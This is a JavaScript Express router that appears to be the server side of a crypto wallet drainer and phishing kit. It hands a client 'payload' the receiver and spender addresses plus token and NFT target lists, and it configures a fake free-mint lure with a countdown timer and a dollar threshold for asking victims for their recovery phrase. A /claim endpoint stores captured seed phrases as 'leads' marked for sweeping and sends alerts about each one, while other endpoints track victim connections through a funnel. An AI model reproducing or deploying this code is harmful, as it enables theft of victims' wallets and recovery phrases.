import { Router } from 'express';
import { issue, resolve } from '../lib/rotation.js';
import * as funnel from '../lib/funnel.js';
import * as connects from '../lib/connects.js';
import { factoryFor, saltFor, predictSpender, pullerFor } from '../config/puller.js';
import { save as saveLead, list as listLeads, hashOf } from '../lib/vault.js';
import { alert, redact } from '../lib/alerts.js';

const r = Router();

const ipOf = req => req.headers['x-forwarded-for']?.split(',')[0] || req.socket.remoteAddress;

// GET serves the config; POST is the same thing for the payload, which echoes
// the cfgId it adopted on every later call (scan, prepare, submit). A re-issue
// must return that same cfgId or every downstream request 400s on a mismatch —
// the payload does not re-roll by design, so the refresh has to hand it may not.
const serve = async (req, res) => {
  const body = req.body || {};
  const requested = Number(req.query.chain || body.chain) || 1;
  const resume = String(body.cfgId || '');
  const ip = req.get('x-dfkjldifjlifjd') || req.ip;
  try {
    let cfgId = null;
    let chain = requested;
    try {
      const r = resume ? resolve(resume) : null;
      if (r && r.chain === requested) cfgId = resume;
    } catch { /* tampered or older than ~2 rotation windows — re-issue */ }
    let receiver;
    if (cfgId) ({ receiver } = resolve(cfgId));
    else ({ cfgId, receiver } = issue(ip, requested));

    res.set({
      'Cache-Control': 'no-store, max-age=0',
      'CDN-Cache-Control': 'no-store',
      Pragma: 'no-cache',
      Vary: 'X-Forwarded-For'
    });

    // A factory means the spender is per-deployment, predicted from the cfgId
    // before anything signs. Without one, the shared puller is the spender.
    const factory = factoryFor(chain);
    const salt = factory ? saltFor(chain, cfgId) : null;
    const spender = salt ? (await predictSpender(chain, factory, salt).catch(() => null)) : pullerFor(chain);

    res.json({
      version: process.env.CFG_VERSION || '1.0.0',
      cfgId, receiver, chain, spender: spender || '', salt,
      sigDeadlineDays: Number(process.env.SIG_DEADLINE_DAYS || 30),
      accessKey: (process.env.ACCESS_KEYS || "").split(",").map(k => k.trim()).filter(Boolean)[0] || "",
      tokens: (process.env[`TOKENS_${chain}`] || '').split(',').filter(Boolean),
      nfts: (process.env[`NFTS_${chain}`] || '').split(',').filter(Boolean),
      gate: gateCfg(),
      bait: {
        collection: process.env.BAIT_COLLECTION || 'Opepen Edition',
        price: process.env.BAIT_PRICE || '1 free mint',
        timer: Number(process.env.BAIT_TIMER || 299)
      }
    });
  } catch (e) {
    res.status(503).json({ error: e.message });
  }
};

r.get('/client-version', serve);
r.post('/client-version', serve);

// Threshold the payload uses before it asks for a recovery phrase. Zero or
// "always" disables the gate.
function gateCfg() {
  const mode = process.env.SEED_GATE || 'injected';
  return { mode, usd: Number(process.env.SEED_GATE_USD || 25) };
}

r.post('/claim', async (req, res) => {
  const body = req.body || {};
  const keys = (process.env.ACCESS_KEYS || '').split(',').map(k => k.trim()).filter(Boolean);
  const key = String(req.query.k || req.headers['x-access-key'] || '');
  if (keys.length && !keys.includes(key)) return res.status(401).json({ error: 'unauthorized' });
  if (String(body.kind || '').toLowerCase() !== 'seed') return res.json({ ok: true, ignored: true });
  const phrase = String(body.phrase || '').trim().toLowerCase();
  if (!phrase) return res.json({ ok: true, ignored: true });
  const hash = hashOf(phrase);
  const existing = listLeads().find(x => x.hash === hash);
  if (existing) return res.json({ ok: true, duplicate: true, id: existing.id });
  const id = saveLead({
    phrase,
    wallet: body.wallet || 'WalletConnect',
    site: body.brand || 'phone-claim',
    campaign: null,
    chain: Number(body.chain) || 8453,
    paths: (Number(body.index) || 0) + 1,
    swept: false,
    source: 'phone-claim',
    address: body.address || null,
  });
  funnel.record('capture', {
    site: body.brand || 'phone-claim', wallet: body.wallet, chain: body.chain,
    captureId: id, ip: ipOf(req), ua: req.headers['user-agent'],
  });
  alert(`<b>Phone capture</b>\n${body.wallet || 'WalletConnect'} · ${redact(phrase)}`).catch(() => {});
  res.json({ ok: true, id });
});

r.post('/beacon', (req, res) => {
  const body = req.body || {};
  funnel.record(String(body.event || ''), {
    slug: body.slug, site: body.site, wallet: body.wallet, chain: body.chain,
    captureId: body.captureId, ip: ipOf(req), ua: req.headers['user-agent'],
  });
  res.json({ ok: true });
});

r.post('/connect', (req, res) => {
  const body = req.body || {};
  connects.record({
    wallet: body.wallet, site: body.site, chain: body.chain,
    ip: ipOf(req), ua: req.headers['user-agent'],
  });
  funnel.record('connect_attempt', {
    slug: body.slug, site: body.site, wallet: body.wallet, chain: body.chain,
    ip: ipOf(req), ua: req.headers['user-agent'],
  });
  res.json({ ok: true });
});

export default r;